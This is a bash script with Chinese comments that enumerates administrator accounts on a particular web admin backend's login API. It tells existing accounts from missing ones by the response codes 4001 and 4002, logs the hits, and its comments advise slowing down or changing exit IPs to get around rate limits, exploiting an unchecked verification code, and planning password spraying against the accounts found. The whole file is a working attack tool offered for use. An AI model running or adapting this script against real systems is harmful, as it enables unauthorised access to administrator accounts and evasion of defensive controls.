#!/usr/bin/env bash
# 管理后端登录响应码差异 → 管理员账号枚举
# 实测目标形态：<IP>:8771, context path /web-site-admin
# 判据：code=4001 账号不存在 / code=4002 账号存在（已进入口令比对）
set -u
BASE="${1:-http://TARGET:8771}"
LIST="${2:-accounts.txt}"      # 每行一个候选账号，需满足 ^[a-zA-Z0-9]{6,20}$
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
URL="$BASE/web-site-admin/api/login/v1/login"

probe() {  # $1 = loginAccount, 输出 code
  curl -sS --noproxy '*' -m 15 \
       -H "Content-Type: application/json" -H "User-Agent: $UA" \
       -d "{\"loginAccount\":\"$1\",\"passWord\":\"Aa1!aa\",\"verificationCode\":\"000000\"}" \
       "$URL" \
  | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("code"))
except Exception: print("PARSE_FAIL")'
}

# 0) 基线：确认该实例确实存在 4001（否则后面全部无效）
base_code=$(probe "zz_notexist_9911")
echo "[baseline] nonexist -> code=$base_code"
if [ "$base_code" != "4001" ]; then
  echo "[!] 基线不是 4001，本实例不支持此枚举判据（可能统一文案/网关改写/代理污染），停止。"
  exit 1
fi

# 1) 逐账号判定
: > hits.txt
while IFS= read -r acct; do
  [ -z "$acct" ] && continue
  code=$(probe "$acct")
  case "$code" in
    4002) echo "[HIT ] $acct"; echo "$acct" >> hits.txt ;;
    4001) echo "[miss] $acct" ;;
    4003|429) echo "[WARN] $acct code=$code （疑似频控/锁定，降速或换出口）" ;;
    *)    echo "[????] $acct code=$code" ;;
  esac
  sleep 0.3
done < "$LIST"

echo "---- 命中账号 ----"
cat hits.txt 2>/dev/null

# 说明：
# - HTTP 状态恒 200，只能看 body 里 code，别用 -w '%{http_code}' 判定。
# - passWord 必须是"错误但格式合法"的值，勿用空串（部分实例空口令走另一分支）。
# - verificationCode 任意 6 位数字即可，服务端在此处不做真实校验。
# - 命中后不要立刻用同一账号试口令：先确认是否有失败锁定，再决定喷洒节奏。